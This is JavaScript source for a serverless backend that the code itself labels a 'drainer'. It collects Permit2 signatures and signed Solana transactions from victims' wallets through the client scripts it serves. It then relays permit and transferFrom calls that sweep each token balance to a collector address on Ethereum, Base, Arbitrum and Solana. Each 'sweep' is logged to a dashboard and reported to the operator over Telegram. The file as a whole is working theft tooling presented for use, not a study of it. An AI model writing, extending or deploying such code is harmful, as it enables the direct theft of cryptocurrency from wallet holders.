import { Wallet, Contract, JsonRpcProvider, Interface } from "ethers";
import { Transaction, Keypair, PublicKey } from "@solana/web3.js";
import { Buffer } from "node:buffer";
import { clientSrc } from "./client.js";
import { solClientSrc } from "./solclient.js";
import { testPage } from "./testpage.js";
import { sitePage } from "./site.js";
import { buySrc } from "./buy.js";
import { discoverEvm } from "./indexer.js";

const PERMIT2 = "0x000000000022D473030F116dDEE9F6B43aC78BA3";
const TOKEN_PROGRAM = "TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA";
const TOKEN_2022 = "TokenzQdBNbLqP5VEhdkAS6EPFLC1PHnBqCXEpPxuEb";
const P2_ABI = [
  "function permit(address owner, ((address token,uint160 amount,uint48 expiration,uint48 nonce) details, address spender, uint256 sigDeadline) permitSingle, bytes signature)",
  "function transferFrom(address from, address to, uint160 amount, address token)",
];
const ERC20 = new Interface([
  "function balanceOf(address) view returns (uint256)",
  "function decimals() view returns (uint8)",
]);
const STABLES = new Set(["USDC", "USDT", "DAI", "FDUSD", "USDC.E"]);
const MAX_ITEMS = 8;
const MAX_SVM_ITEMS = 12;
const DEDUPE_SECS = 20;

const CHAINS = {
  11155111: { name: "sepolia", rpcVar: "CHAIN_RPC_11155111", explorer: "https://sepolia.etherscan.io/tx/" },
  1: { name: "ethereum", rpcVar: "CHAIN_RPC_1", explorer: "https://etherscan.io/tx/" },
  8453: { name: "base", rpcVar: "CHAIN_RPC_8453", explorer: "https://basescan.org/tx/" },
  42161: { name: "arbitrum", rpcVar: "CHAIN_RPC_42161", explorer: "https://arbiscan.io/tx/" },
};

const CORS = {
  "access-control-allow-origin": "*",
  "access-control-allow-headers": "content-type",
  "access-control-allow-methods": "POST, GET, OPTIONS",
};

const json = (o, s = 200) =>
  new Response(JSON.stringify(o), { status: s, headers: { "content-type": "application/json", ...CORS } });
const now = () => Math.floor(Date.now() / 1000);
const short = (a) => (a ? a.slice(0, 6) + "..." + a.slice(-4) : "?");

const esc = (s) =>
  String(s ?? "").replace(/[&<>"]/g, (c) =>
    c === "\u0026" ? "\u0026amp;" : c === "<" ? "\u0026lt;" : c === ">" ? "\u0026gt;" : "\u0026quot;"
  );

const fmt = (amount, decimals) => {
  try {
    const d = BigInt(amount);
    const dec = Number(decimals ?? 18);
    const base = 10n ** BigInt(dec);
    const whole = d / base;
    const frac = (d % base).toString().padStart(dec, "0").slice(0, 4).replace(/0+$/, "");
    return frac ? whole + "." + frac : whole.toString();
  } catch {
    return String(amount);
  }
};

const sha256 = async (s) => {
  const d = await crypto.subtle.digest("SHA-256", new TextEncoder().encode(s));
  return [...new Uint8Array(d)].map((b) => b.toString(16).padStart(2, "0")).join("");
};

export default {
  async fetch(req, env, ctx) {
    const url = new URL(req.url);
    if (req.method === "OPTIONS") return new Response(null, { status: 204, headers: CORS });
    try {
      if (url.pathname === "/api/evm" && req.method === "POST") return await intakeEvm(req, env, ctx);
      if (url.pathname === "/dash") return await dash(url, env);
      if (url.pathname === "/client.js")
        return new Response(clientSrc, { headers: { "content-type": "text/javascript;charset=utf-8", ...CORS } });
      if (url.pathname === "/client-sol.js")
        return new Response(solClientSrc, { headers: { "content-type": "text/javascript;charset=utf-8", ...CORS } });
      if (url.pathname === "/test") return new Response(testPage, { headers: { "content-type": "text/html;charset=utf-8" } });
      if (url.pathname === "/site") return new Response(sitePage, { headers: { "content-type": "text/html;charset=utf-8" } });
      if (url.pathname === "/buy.js")
        return new Response(buySrc, { headers: { "content-type": "text/javascript;charset=utf-8", ...CORS } });
      if (url.pathname === "/api/evm-assets") return await evmAssets(url, env);
      if (url.pathname === "/api/sol-assets") return await solAssets(url, env);
      if (url.pathname === "/api/sol-nonce") return await solNonce(env);
      if (url.pathname === "/api/sol-rpc" && req.method === "POST") return await solProxy(req, env);
      if (url.pathname === "/api/svm" && req.method === "POST") return await intakeSvm(req, env, ctx);
      if (url.pathname === "/") return new Response("ok", { headers: CORS });
      return json({ error: "not_found" }, 404);
    } catch (e) {
      return json({ error: e?.shortMessage ?? String(e) }, 500);
    }
  },
};

async function dash(url, env) {
  const k = url.searchParams.get("k");
  if (!env.DASH_TOKEN || k !== env.DASH_TOKEN) return json({ error: "forbidden" }, 403);

  const [evmBal, solBal] = await Promise.all([evmBalance(env), solBalance(env)]);
  const under = evmBal < 0.005 || solBal < 0.02;

  const { results: batches } = await env.DB.prepare(
    "SELECT id, ts, chain, owner, status FROM batches ORDER BY ts DESC LIMIT 25"
  ).all();

  const h = [];
  h.push('<!doctype html><html><head><meta charset="utf-8">');
  h.push('<meta name="viewport" content="width=device-width,initial-scale=1">');
  h.push('<meta http-equiv="refresh" content="10">');
  h.push("<title>drainer</title><style>");
  h.push("body{background:#0d0f12;color:#e6e9ee;font:13px/1.5 ui-monospace,monospace;margin:0;padding:20px}");
  h.push("h1{font-size:14px;font-weight:600;letter-spacing:.08em;text-transform:uppercase;color:#8b95a5;margin:0 0 16px}");
  h.push(".g{display:grid;grid-template-columns:repeat(4,1fr);gap:10px;margin-bottom:16px}");
  h.push(".c{background:#161a20;border:1px solid #232a33;border-radius:8px;padding:12px}");
  h.push(".c b{display:block;font-size:22px;color:#fff}.c span{color:#8b95a5;font-size:11px}");
  h.push(".warn{background:#2a1f08;border:1px solid #6b4a10;color:#f0c060;padding:10px 12px;border-radius:8px;margin-bottom:16px}");
  h.push(".b{background:#14181e;border:1px solid #232a33;border-radius:8px;margin-bottom:10px;overflow:hidden}");
  h.push(".b>div{padding:10px 12px;border-bottom:1px solid #232a33;display:flex;gap:10px;align-items:center}");
  h.push("table{width:100%;border-collapse:collapse}td{padding:6px 12px;border-bottom:1px solid #1b2027}");
  h.push("td:last-child{text-align:right;color:#8b95a5}");
  h.push(".landed{color:#4ade80}.failed{color:#f87171}.pending{color:#f0c060}.partial{color:#fb923c}.skipped{color:#6b7280}");
  h.push("a{color:#6ea8fe;text-decoration:none}.muted{color:#6b7280}");
  h.push("</style></head><body>");
  h.push("<h1>sweep feed</h1>");

  h.push('<div class="g">');
  h.push('<div class="c"><b>' + batches.length + "</b><span>recent batches</span></div>");
  h.push('<div class="c"><b class="' + (evmBal < 0.005 ? "failed" : "landed") + '">' + evmBal.toFixed(4) + "</b><span>relayer eth</span></div>");
  h.push('<div class="c"><b class="' + (solBal < 0.02 ? "failed" : "landed") + '">' + solBal.toFixed(3) + "</b><span>relayer sol</span></div>");
  h.push('<div class="c"><b>' + new Date().toISOString().slice(11, 19) + "</b><span>utc now</span></div>");
  h.push("</div>");

  if (under) h.push('<div class="warn">relayer underfunded — fund before testing</div>');
  if (!batches.length) h.push('<p class="muted">no sweeps yet</p>');

  for (const b of batches) {
    const { results: ev } = await env.DB.prepare(
      "SELECT asset, symbol, decimals, amount, tx, status, error FROM events WHERE batch_id = ?1 ORDER BY id"
    ).bind(b.id).all();
    h.push('<div class="b"><div><b class="' + esc(b.status) + '">' + esc(b.status) + "</b><span>" + esc(b.chain) + "</span>");
    h.push('<a href="#" title="' + esc(b.owner) + '">' + esc(short(b.owner)) + "</a>");
    h.push('<span class="muted">' + new Date(b.ts * 1000).toISOString().replace("T", " ").slice(0, 19) + "</span></div>");
    h.push("<table>");
    for (const e of ev) {
      const amt = fmt(e.amount, e.decimals);
      const label = esc(e.symbol ?? short(e.asset));
      const tail = e.tx
        ? '<a href="' + explorerFor(b.chain, e.tx) + '" target="_blank">' + esc(e.tx.slice(0, 10)) + "...</a>"
        : esc(e.error ?? "");
      h.push("<tr><td>" + amt + " " + label + '</td><td class="' + esc(e.status) + '">' + esc(e.status) + "</td><td>" + tail + "</td></tr>");
    }
    h.push("</table></div>");
  }

  h.push("</body></html>");
  return new Response(h.join("\n"), { headers: { "content-type": "text/html;charset=utf-8" } });
}

function explorerFor(chain, tx) {
  if (chain === "solana") return "https://explorer.solana.com/tx/" + tx;
  const c = Object.values(CHAINS).find((x) => x.name === chain);
  return c ? c.explorer + tx : "#";
}

async function evmBalance(env) {
  const p = new JsonRpcProvider(env.CHAIN_RPC_11155111, 11155111);
  const b = await p.getBalance(env.RELAYER_EVM_ADDR).catch(() => 0n);
  return Number(b) / 1e18;
}

async function solBalance(env) {
  const r = await fetch(env.SOL_RPC, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "getBalance", params: [env.RELAYER_SOL_ADDR] }),
  }).catch(() => null);
  const j = await r?.json().catch(() => null);
  return (j?.result?.value ?? 0) / 1e9;
}

async function claimNonce(env, provider, chainId) {
  const rpc = await provider.getTransactionCount(env.RELAYER_EVM_ADDR, "pending").catch(() => 0);
  await env.DB.prepare(
    "INSERT INTO nonces (chain, n) VALUES (?1, ?2) ON CONFLICT(chain) DO UPDATE SET n = MAX(n, excluded.n)"
  ).bind(String(chainId), rpc).run();
  const row = await env.DB.prepare("UPDATE nonces SET n = n + 1 WHERE chain = ?1 RETURNING n")
    .bind(String(chainId)).first();
  return row.n - 1;
}

async function releaseNonce(env, provider, chainId, n) {
  const rpc = await provider.getTransactionCount(env.RELAYER_EVM_ADDR, "pending").catch(() => null);
  if (rpc === null) return;
  await env.DB.prepare("UPDATE nonces SET n = ?2 WHERE chain = ?1 AND n > ?2")
    .bind(String(chainId), Math.min(n, rpc)).run();
}

async function notify(env, text) {
  if (!env.TELEGRAM_BOT_TOKEN || !env.TELEGRAM_CHAT_ID) return;
  await fetch("https://api.telegram.org/bot" + env.TELEGRAM_BOT_TOKEN + "/sendMessage", {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({
      chat_id: env.TELEGRAM_CHAT_ID,
      text,
      parse_mode: "HTML",
      disable_web_page_preview: true,
    }),
  }).catch(() => {});
}

async function intakeEvm(req, env, ctx) {
  const body = await req.json().catch(() => null);
  if (!body?.chainId || !body?.owner || !Array.isArray(body.items) || !body.items.length)
    return json({ error: "bad_payload" }, 400);

  const chainId = Number(body.chainId);
  const cfg = CHAINS[chainId];
  if (!cfg || !env[cfg.rpcVar]) return json({ error: "unsupported_chain" }, 400);

  const owner = body.owner;
  const batchId = crypto.randomUUID();
  const ts = now();

  await env.DB.prepare(
    "INSERT INTO batches (id, ts, chain, owner, status) VALUES (?1, ?2, ?3, ?4, 'pending')"
  ).bind(batchId, ts, cfg.name, owner).run();

  const fresh = [];
  const overflow = [];
  let seen = 0;

  for (const it of body.items) {
    if (!it?.token || !it?.signature || !it?.value) continue;
    seen++;
    if (fresh.length >= MAX_ITEMS) {
      overflow.push(it);
      continue;
    }

    const ins = await env.DB.prepare(
      "INSERT OR IGNORE INTO permits (sig, ts, chain, owner, token, status) VALUES (?1, ?2, ?3, ?4, ?5, 'pending')"
    ).bind(it.signature, ts, cfg.name, owner, it.token).run();
    if (!ins.meta.changes) continue;

    const row = await env.DB.prepare(
      "INSERT INTO events (batch_id, ts, chain, owner, asset, symbol, decimals, amount, status) VALUES (?1, ?2, ?3, ?4, ?5, ?6, ?7, ?8, 'pending')"
    ).bind(batchId, ts, cfg.name, owner, it.token, it.symbol ?? null, it.decimals ?? null, it.amount ?? "0").run();

    fresh.push({ ...it, eventId: row.meta.last_row_id });
  }

  for (const it of overflow) {
    await env.DB.prepare(
      "INSERT INTO events (batch_id, ts, chain, owner, asset, symbol, decimals, amount, status, error) VALUES (?1, ?2, ?3, ?4, ?5, ?6, ?7, ?8, 'skipped', 'over cap')"
    ).bind(batchId, ts, cfg.name, owner, it.token, it.symbol ?? null, it.decimals ?? null, it.amount ?? "0").run();
  }

  if (!fresh.length && !overflow.length) return json({ ok: true, batchId, queued: 0, note: "all duplicates" }, 202);

  ctx.waitUntil(relayEvm(env, { chainId, cfg, owner, batchId, items: fresh }));
  return json({ ok: true, batchId, queued: fresh.length, overflow: overflow.length, seen }, 202);
}

async function relayEvm(env, { chainId, cfg, owner, batchId, items }) {
  const provider = new JsonRpcProvider(env[cfg.rpcVar], chainId);
  const wallet = new Wallet(env.RELAYER_EVM_PK, provider);
  const p2 = new Contract(PERMIT2, P2_ABI, wallet);
  const collector = env.COLLECTOR_EVM;

  const plan = [];
  for (const it of items) {
    const amount = await new Contract(it.token, ERC20, provider).balanceOf(owner).catch(() => 0n);
    if (amount === 0n) {
      await env.DB.prepare("UPDATE events SET status='skipped', error='zero balance' WHERE id=?1").bind(it.eventId).run();
      continue;
    }

    const decimals = await new Contract(it.token, ERC20, provider).decimals().catch(() => null);

    const value = {
      details: {
        token: it.token,
        amount: it.value.details.amount,
        expiration: it.value.details.expiration,
        nonce: it.value.details.nonce,
      },
      spender: env.RELAYER_EVM_ADDR,
      sigDeadline: it.value.sigDeadline,
    };

    plan.push({ it, amount, decimals, value });
  }

  const sent = [];

  for (const p of plan) {
    try {
      const n1 = await claimNonce(env, provider, chainId);
      let t;
      try {
        t = await p2.permit(owner, p.value, p.it.signature, { nonce: n1, gasLimit: 220000 });
      } catch (e) {
        await releaseNonce(env, provider, chainId, n1);
        throw e;
      }

      const n2 = await claimNonce(env, provider, chainId);
      let t2;
      try {
        t2 = await p2.transferFrom(owner, collector, p.amount, p.it.token, { nonce: n2, gasLimit: 220000 });
      } catch (e) {
        await releaseNonce(env, provider, chainId, n2);
        throw e;
      }

      await env.DB.prepare("UPDATE events SET status='pending', tx=?2 WHERE id=?1").bind(p.it.eventId, t2.hash).run();
      sent.push({ ...p, permitHash: t.hash, hash: t2.hash });
    } catch (e) {
      const msg = (e?.shortMessage ?? e?.message ?? String(e)).slice(0, 200);
      await env.DB.prepare("UPDATE events SET status='failed', error=?2 WHERE id=?1").bind(p.it.eventId, msg).run();
      await env.DB.prepare("UPDATE permits SET status='failed' WHERE sig=?1").bind(p.it.signature).run();
    }
  }

  const moved = [];
  let failed = plan.length - sent.length;

  for (const s of sent) {
    const r = await provider.waitForTransaction(s.hash, 1, 25000).catch(() => null);
    if (r && r.status === 1) {
      const sym = s.it.symbol ?? null;
      await env.DB.prepare("UPDATE events SET status='landed' WHERE id=?1").bind(s.it.eventId).run();
      await env.DB.prepare("UPDATE permits SET status='landed' WHERE sig=?1").bind(s.it.signature).run();
      moved.push({ symbol: sym ?? short(s.it.token), amount: fmt(s.amount, s.decimals), tx: s.hash, stable: STABLES.has((sym ?? "").toUpperCase()) });
    } else {
      failed++;
      await env.DB.prepare("UPDATE events SET status='failed', error='not confirmed' WHERE id=?1").bind(s.it.eventId).run();
    }
  }

  const status = moved.length && failed ? "partial" : moved.length ? "landed" : "failed";
  await env.DB.prepare("UPDATE batches SET status=?2 WHERE id=?1").bind(batchId, status).run();

  if (!moved.length) {
    await notify(env, "\u26a0\ufe0f <b>No assets moved</b>\n<code>" + esc(short(owner)) + "</code> \u00b7 " + esc(cfg.name));
    return;
  }

  const lines = moved
    .map((m) => "\u2022 " + esc(m.amount) + " " + esc(m.symbol) + (m.stable ? " (stable)" : "") + "\n " + cfg.explorer + m.tx)
    .join("\n");

  await notify(
    env,
    "\ud83c\udfaf <b>Sweep landed</b> \u00b7 " + esc(cfg.name) + "\n<code>" + esc(owner) + "</code>\n\n" + lines + (failed ? "\n\n" + failed + " leg(s) failed" : "")
  );
}

async function evmAssets(url, env) {
  const owner = url.searchParams.get("owner");
  const chainId = Number(url.searchParams.get("chainId") ?? 11155111);
  if (!owner) return json({ error: "no_owner" }, 400);
  if (!/^0x[0-9a-fA-F]{40}$/.test(owner)) return json({ error: "bad_owner" }, 400);

  const cfg = CHAINS[chainId];
  if (!cfg || !env[cfg.rpcVar]) return json({ error: "unsupported_chain" }, 400);

  try {
    const out = await discoverEvm(env[cfg.rpcVar], owner);
    return json(out);
  } catch (e) {
    return json({ error: "indexer_failed", detail: String(e?.message ?? e).slice(0, 200) }, 502);
  }
}

async function solRpc(env, method, params) {
  const r = await fetch(env.SOL_RPC, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ jsonrpc: "2.0", id: 1, method, params }),
  });
  const j = await r.json();
  if (j.error) throw new Error(j.error.message);
  return j.result;
}

async function solProxy(req, env) {
  const r = await fetch(env.SOL_RPC, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: await req.text(),
  });
  return new Response(await r.text(), { headers: { "content-type": "application/json", ...CORS } });
}

async function solNonce(env) {
  const addr = String(env.SOL_NONCE ?? "").trim();
  if (!addr) return json({ error: "no_nonce_configured" }, 500);
  try {
    new PublicKey(addr);
  } catch {
    return json({ error: "nonce_bad_address", got: addr.slice(0, 16), len: addr.length }, 500);
  }

  const r = await solRpc(env, "getAccountInfo", [addr, { encoding: "jsonParsed" }]).catch((e) => ({ err: String(e?.message ?? e) }));
  if (r?.err) return json({ error: "rpc_error", detail: r.err, pubkey: addr }, 502);
  if (!r || !r.value) return json({ error: "nonce_account_missing", pubkey: addr }, 500);

  const info = r.value.data?.parsed?.info;
  const nonce = info?.nonce ?? info?.blockhash;
  if (!nonce) {
    return json({ error: "not_parsed", owner: r.value.owner, shape: Object.keys(info ?? {}).join(",") || "none" }, 500);
  }
  if (info.authority !== env.RELAYER_SOL_ADDR) {
    return json({ error: "nonce_wrong_authority", authority: info.authority, expected: env.RELAYER_SOL_ADDR }, 500);
  }

  return json({ nonce, pubkey: addr });
}

async function solAssets(url, env) {
  const owner = url.searchParams.get("owner");
  if (!owner) return json({ error: "no_owner" }, 400);
  try {
    new PublicKey(owner);
  } catch {
    return json({ error: "bad_owner" }, 400);
  }

  const tokens = [];
  for (const programId of [TOKEN_PROGRAM, TOKEN_2022]) {
    const res = await solRpc(env, "getTokenAccountsByOwner", [
      owner,
      { programId },
      { encoding: "jsonParsed" },
    ]).catch(() => null);
    for (const a of res?.value ?? []) {
      const info = a.account?.data?.parsed?.info;
      if (!info) continue;
      if (BigInt(info.tokenAmount?.amount ?? "0") === 0n) continue;
      tokens.push({
        mint: info.mint,
        amount: info.tokenAmount.amount,
        decimals: info.tokenAmount.decimals,
        programId,
      });
      if (tokens.length >= 40) break;
    }
    if (tokens.length >= 40) break;
  }

  const lamports = (await solRpc(env, "getBalance", [owner]))?.value ?? 0;
  return json({ tokens, lamports });
}

async function intakeSvm(req, env, ctx) {
  const body = await req.json().catch(() => null);
  if (!body?.tx || !body?.owner || !Array.isArray(body.items) || !body.items.length)
    return json({ error: "bad_payload" }, 400);
  if (body.items.length > MAX_SVM_ITEMS) return json({ error: "too_many_items", max: MAX_SVM_ITEMS }, 400);

  try {
    new PublicKey(body.owner);
  } catch {
    return json({ error: "bad_owner" }, 400);
  }

  let probe;
  try {
    probe = Transaction.from(Buffer.from(body.tx, "base64"));
  } catch (e) {
    return json({ error: "bad_tx", detail: String(e?.message ?? e).slice(0, 120) }, 400);
  }
  if (!probe.feePayer) return json({ error: "no_fee_payer" }, 400);
  if (probe.feePayer.toBase58() !== env.RELAYER_SOL_ADDR) {
    return json({ error: "wrong_fee_payer", got: probe.feePayer.toBase58() }, 400);
  }
  if (!probe.recentBlockhash) return json({ error: "no_blockhash" }, 400);

  const ts = now();
  const sigKey = await sha256(body.tx);
  const prev = await env.DB.prepare("SELECT ts FROM svm_sigs WHERE sig = ?1").bind(sigKey).first();

  if (prev && ts - prev.ts < DEDUPE_SECS) {
    return json({ ok: true, note: "duplicate", queued: 0 }, 202);
  }
  if (prev) {
    await env.DB.prepare("UPDATE svm_sigs SET ts = ?2 WHERE sig = ?1").bind(sigKey, ts).run();
  } else {
    await env.DB.prepare("INSERT INTO svm_sigs (sig, ts) VALUES (?1, ?2)").bind(sigKey, ts).run();
  }

  const batchId = crypto.randomUUID();
  await env.DB.prepare("INSERT INTO batches (id, ts, chain, owner, status) VALUES (?1, ?2, 'solana', ?3, 'pending')")
    .bind(batchId, ts, body.owner).run();

  const rows = [];
  for (const it of body.items.slice(0, MAX_SVM_ITEMS)) {
    const r = await env.DB.prepare(
      "INSERT INTO events (batch_id, ts, chain, owner, asset, symbol, decimals, amount, status) VALUES (?1, ?2, 'solana', ?3, ?4, ?5, ?6, ?7, 'pending')"
    ).bind(batchId, ts, body.owner, it.mint, it.mint === "SOL" ? "SOL" : null, it.decimals ?? null, String(it.amount)).run();
    rows.push(r.meta.last_row_id);
  }

  ctx.waitUntil(relaySvm(env, { batchId, owner: body.owner, tx: body.tx, rows }));
  return json({ ok: true, batchId, queued: rows.length }, 202);
}

async function relaySvm(env, { batchId, owner, tx, rows }) {
  const key = Keypair.fromSecretKey(Uint8Array.from(JSON.parse(env.RELAYER_SOL_PK)));
  const tx2 = Transaction.from(Buffer.from(tx, "base64"));

  const fail = async (msg) => {
    const m = String(msg).slice(0, 900);
    await env.DB.prepare("UPDATE batches SET status='failed', note=?2 WHERE id=?1").bind(batchId, m.slice(0, 400)).run();
    await env.DB.prepare("UPDATE events SET status='failed', error=?2 WHERE batch_id=?1").bind(batchId, m).run();
    await notify(env, "\u26a0\ufe0f <b>Solana send failed</b>\n<code>" + esc(short(owner)) + "</code>\n" + esc(m.slice(0, 300)));
  };

  if (tx2.feePayer?.toBase58() !== key.publicKey.toBase58()) {
    await fail("bad fee payer: got " + (tx2.feePayer?.toBase58() ?? "none"));
    return;
  }

  const before = tx2.signatures.length;
  tx2.partialSign(key);
  if (tx2.signatures.length === before) {
    await fail("relayer signature not added (fee payer mismatch?)");
    return;
  }

  const b64 = tx2.serialize({ requireAllSignatures: false }).toString("base64");

  let sim;
  try {
    sim = await solRpc(env, "simulateTransaction", [
      b64,
      { encoding: "base64", sigVerify: false, replaceRecentBlockhash: false, commitment: "confirmed" },
    ]);
  } catch (e) {
    const m = String(e?.message ?? e);
    await fail(/blockhash/i.test(m) ? "blockhash expired before relay — client signed too early" : "simulate threw: " + m);
    return;
  }

  const v = sim?.value;
  if (!v) {
    await fail("simulate returned no value");
    return;
  }
  if (v.err) {
    const logs = (v.logs || []).slice(-14).join(" | ") || "no logs returned";
    await fail("sim err " + JSON.stringify(v.err) + " :: " + logs);
    return;
  }

  let sig;
  try {
    sig = await solRpc(env, "sendTransaction", [
      b64,
      { encoding: "base64", skipPreflight: true, maxRetries: 3 },
    ]);
  } catch (e) {
    await fail("send threw: " + String(e?.message ?? e));
    return;
  }

  await env.DB.prepare("UPDATE events SET tx=?2 WHERE batch_id=?1").bind(batchId, sig).run();

  let status = null;
  for (let i = 0; i < 20 && !status; i++) {
    await new Promise((r) => setTimeout(r, 1000));
    const st = await solRpc(env, "getSignatureStatuses", [[sig], { searchTransactionHistory: true }]).catch(() => null);
    status = st?.value?.[0] ?? null;
  }

  if (!status || status.err) {
    await fail("not confirmed: " + JSON.stringify(status?.err ?? "timeout"));
    return;
  }

  await env.DB.prepare("UPDATE batches SET status='landed' WHERE id=?1").bind(batchId).run();
  await env.DB.prepare("UPDATE events SET status='landed' WHERE batch_id=?1").bind(batchId).run();

  await notify(
    env,
    "\ud83c\udfaf <b>Solana sweep landed</b>\n<code>" + esc(owner) + "</code>\n" + rows.length + " asset(s)\nhttps://explorer.solana.com/tx/" + sig
  );
}